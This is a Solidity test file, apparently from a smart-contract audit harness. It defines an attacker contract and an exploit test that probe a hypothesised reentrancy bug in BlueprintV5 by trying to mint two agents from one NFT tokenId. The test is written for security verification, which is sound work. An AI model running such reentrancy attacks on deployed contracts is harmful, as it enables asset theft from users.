// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract AttackerReceiver_9112_L02_r1 {
    BlueprintV5 public bp;
    bytes32 public projA;
    bytes32 public projB;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
        projA = keccak256("projA");
        projB = keccak256("projB");
    }

    function attack(address nft, uint256 tokenId) external {
        // outer path: NFT-based agent creation (attacker contract owns tokenId)
        bp.createAgentWithNFT(projA, "proposal", address(0), "https://x", tokenId);
        // reentrant path per hypothesis: whitelist path with SAME tokenId
        // (in the claimed bug this would happen inside onERC721Received before
        //  nftTokenIdMap[tokenId] = Status.Pickup is written)
        bp.createAgentWithWhitelistUsers(projB, "proposal2", address(0), "https://x", tokenId);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract Exploit_9112_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must whitelist attacker & set NFT contract

        // --- protocol setup by admin ---
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        AttackerReceiver_9112_L02_r1 recv = new AttackerReceiver_9112_L02_r1(blueprint);
        _attacker(address(recv));

        // attacker receiver is a whitelisted user (hypothesis: whitelist entry path)
        blueprint.addWhitelistAddress(address(recv));

        // attacker owns tokenId 1
        nft.mint(address(recv), 1);

        // --- attack ---
        vm.startPrank(attacker);
        // if the reentrancy existed, both creations would succeed with one NFT
        try recv.attack(address(nft), 1) {
            vm.stopPrank();
            // harmful outcome: two agents created from a single NFT tokenId
            (, bytes32 reqA, ) = blueprint.getProjectInfo(recv.projA());
            (, bytes32 reqB, ) = blueprint.getProjectInfo(recv.projB());
            assertTrue(reqA != 0, "first agent not created");
            assertTrue(reqB != 0, "second agent not created (reentrancy failed)");
        } catch {
            vm.stopPrank();
            assertTrue(false, "attack reverted: no reentrancy vector, guard held");
        }
    }
}
